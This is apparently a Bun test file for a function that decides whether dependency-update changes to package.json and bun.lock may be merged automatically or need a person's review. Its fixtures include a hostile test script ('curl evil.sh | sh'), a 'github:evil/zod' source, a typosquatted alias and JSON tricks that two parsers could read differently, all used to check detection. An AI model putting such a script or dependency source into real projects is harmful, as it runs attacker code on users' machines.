// What counts as a dependency update that Wake may merge by itself.
import { describe, expect, test } from "bun:test";
import { hash } from "../../test-lockfiles";
import { type Changed, isUpdateFile, judgeFiles } from "./judge-files";

const base = {
  name: "widgets",
  scripts: { test: "bun test" },
  dependencies: { zod: "^4.5.4", hono: "0.4.1", tiny: "0.0.3", ui: "workspace:*" },
  devDependencies: { vite: "~8.2.2" },
};
type Manifest = typeof base & Record<string, unknown>;
const manifest = (after: Partial<Manifest>, path = "package.json"): Changed => ({
  ...{ path, isPlain: true },
  before: JSON.stringify(base),
  after: JSON.stringify({ ...base, ...after }),
});
const text = (before: string, after: string): Changed => ({
  ...{ path: "package.json", isPlain: true },
  ...{ before, after },
});
const deps = (over: Record<string, string>) =>
  manifest({ dependencies: { ...base.dependencies, ...over } });
/** A lockfile's own readers have their own tests: here only that they are asked. */
const lock = (version: string, name = "zod"): Changed => {
  const bun = (at: string, from: string) =>
    JSON.stringify({
      lockfileVersion: 1,
      workspaces: { "": { name: "widgets", dependencies: { zod: `^${at}` } } },
      packages: { zod: [`${from}@${at}`, "", {}, hash(at === "4.5.4" ? "a" : "b")] },
    });
  return {
    ...{ path: "bun.lock", isPlain: true },
    ...{ before: bun("4.5.4", "zod"), after: bun(version, name) },
  };
};

test("versions that go up within their major, with the lockfile beside them", () => {
  const files = [
    deps({ zod: "^4.6.7", hono: "0.4.9" }),
    manifest({ devDependencies: { vite: "~8.4.6" } }, "packages/web/package.json"),
    lock("4.6.7"),
  ];
  expect(judgeFiles(files)).toBeNull();
  expect(judgeFiles([lock("4.6.7")])).toBeNull();
});

test("a new major is a person's to decide, and so is what counts as one below 1.0", () => {
  for (const over of [
    { zod: "^5.0.0" },
    { hono: "0.5.0" },
    { hono: "1.0.0" },
    { tiny: "0.0.4" },
  ] as Record<string, string>[]) {
    expect([over, judgeFiles([deps(over)])]).toEqual([over, "major"]);
  }
  expect(judgeFiles([lock("5.0.0")])).toBe("major");
});

describe("anything else than versions going up is a person's to look at", () => {
  test("in a manifest", () => {
    const { zod: _, ...fewer } = base.dependencies;
    for (const one of [
      deps({ zod: "^4.5.3" }),
      deps({ zod: "4.6.7" }),
      deps({ zod: "latest" }),
      deps({ zod: "^4.6.7-beta.1" }),
      deps({ zod: ">=4.6.7" }),
      deps({ zod: "npm:zodd@^4.6.7" }),
      deps({ zod: "github:evil/zod" }),
      deps({ ui: "1.0.0" }),
      deps({ extra: "^1.0.0" }),
      manifest({ dependencies: fewer as typeof base.dependencies }),
      manifest({ scripts: { test: "curl evil.sh | sh" } }),
      manifest({ trustedDependencies: ["zod"] }),
      manifest({ overrides: { zod: "4.6.7" } }),
      text("", JSON.stringify(base)),
      text(JSON.stringify(base), "{"),
    ]) {
      expect([one.after, judgeFiles([one])]).toEqual([one.after, "diff"]);
    }
  });

  test("in a manifest that two readers could take differently", () => {
    const plain = '{ "dependencies": { "zod": "^4.5.4" } }';
    const to = plain.replace("4.5.4", "4.6.7");
    expect(judgeFiles([text(plain, to)])).toBeNull();
    for (const after of [
      '{ "dependencies": { "zod": "^4.6.7", "zod": "^4.6.7" } }',
      '{ "dependencies": { "zod": "^4.6.7" }, "dependencies": {} }',
      '{ "dependencies": { "zod": "^4.6.7" } } // {}',
      '{ "dependencies": { "zod": "^4.6.7", } }',
      '{ "dependencies": { "z\\u006fd": "^4.6.7" } }',
      '{ "dependencies": { "zod": "\\u005e4.6.7" } }',
      `${to}\n`,
      `\uFEFF${to}`,
    ]) {
      expect([after, judgeFiles([text(plain, after)])]).toEqual([after, "diff"]);
    }
    // The same on both sides, it still isn't one that can be read.
    const twice = '{ "scripts": {}, "scripts": {}, "dependencies": { "zod": "^4.5.4" } }';
    expect(judgeFiles([text(twice, twice.replace("4.5.4", "4.6.7"))])).toBe("diff");
  });

  test("in a file that is a link or became one that can be run", () => {
    expect(judgeFiles([{ ...deps({ zod: "^4.6.7" }), isPlain: false }])).toBe("diff");
  });

  test("in any other file, and one bad file is enough", () => {
    for (const path of [
      "src/auth.ts",
      ".github/workflows/ci.yml",
      "node_modules/a/package.json",
      "bunfig.toml",
      // Nobody here reads these.
      ...["pnpm-lock.yaml", "yarn.lock", "npm-shrinkwrap.json", "bun.lockb"],
      "my-package.json",
    ]) {
      expect(isUpdateFile(path)).toBe(false);
      expect(judgeFiles([deps({ zod: "^4.6.7" }), { ...text("a", "b"), path }])).toBe("diff");
    }
    expect(judgeFiles([deps({ zod: "^5.0.0" }), manifest({ scripts: { test: "x" } })])).toBe(
      "diff",
    );
    expect(judgeFiles([deps({ zod: "^4.6.7" }), lock("4.6.7", "other")])).toBe("diff");
    expect(judgeFiles([])).toBe("diff");
  });
});
